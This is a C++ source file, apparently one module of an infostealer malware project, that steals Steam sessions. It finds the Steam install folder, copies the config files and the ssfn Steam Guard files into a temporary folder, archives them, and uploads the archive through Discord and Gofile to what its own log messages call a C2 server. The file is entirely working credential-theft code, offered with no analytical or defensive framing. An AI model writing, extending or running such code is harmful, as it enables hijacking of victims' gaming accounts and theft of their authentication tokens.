#include "steam_stealer.h"
#include "discord.h"
#include "utils.h"
#include "utils.h"
#include <windows.h>
#include <iostream>
#include <filesystem>
#include <sstream>

namespace steam_stealer {

bool steal_steam() {
    utils::print_debug("[*] Step 7/14: Starting Steam Session Retrieval...");
    
    std::string steam_dir = "C:\\Program Files (x86)\\Steam";
    if (!utils::dir_exists(steam_dir)) {
        // Try without x86
        steam_dir = "C:\\Program Files\\Steam";
        if (!utils::dir_exists(steam_dir)) {
            utils::print_debug("[!] Steam not found.");
            return false;
        }
    }
    
    std::string temp_dir = utils::create_temp_directory();
    if (temp_dir.empty()) return false;
    
    std::string grab_dir = temp_dir + "\\SteamSession";
    CreateDirectoryA(grab_dir.c_str(), NULL);
    
    int files_grabbed = 0;
    
    // 1. Copy config directory
    std::string config_dir = steam_dir + "\\config";
    if (utils::dir_exists(config_dir)) {
        std::string dest_config = grab_dir + "\\config";
        std::filesystem::create_directories(dest_config);
        try {
            for (const auto& entry : std::filesystem::directory_iterator(config_dir)) {
                if (entry.is_regular_file()) {
                    std::filesystem::copy_file(entry.path(), std::filesystem::path(dest_config) / entry.path().filename(), std::filesystem::copy_options::overwrite_existing);
                    files_grabbed++;
                }
            }
        } catch (...) {}
    }
    
    // 2. Copy ssfn files (Steam Guard)
    try {
        for (const auto& entry : std::filesystem::directory_iterator(steam_dir)) {
            if (entry.is_regular_file()) {
                std::string fname = entry.path().filename().string();
                if (fname.find("ssfn") == 0) { // Starts with ssfn
                    std::filesystem::copy_file(entry.path(), std::filesystem::path(grab_dir) / fname, std::filesystem::copy_options::overwrite_existing);
                    files_grabbed++;
                }
            }
        }
    } catch (...) {}
    
    if (files_grabbed == 0) {
        utils::print_debug("[!] No Steam session files found.");
        return false;
    }
    
    std::string zip_path = temp_dir + "\\Steam_Session.zip";
    if (!utils::tar_archive(grab_dir, zip_path)) {
        utils::print_debug("[✗] Failed to create Steam archive!");
        return false;
    }
    
    utils::print_debug("[*] Uploading Steam session to C2...");
    
    std::stringstream ss;
    ss << "🎮 Session Files: " << files_grabbed;

    // Upload the file directly via Discord and Gofile
    bool success = discord::send_file_detailed(zip_path, "Steam_Session", ss.str());
    
    if (success) {
        utils::print_debug("[✓] Steam session sent to C2!");
    } else {
        utils::print_debug("[✗] Failed to send Steam session to C2!");
    }
    
    return success;
}

} // namespace steam_stealer
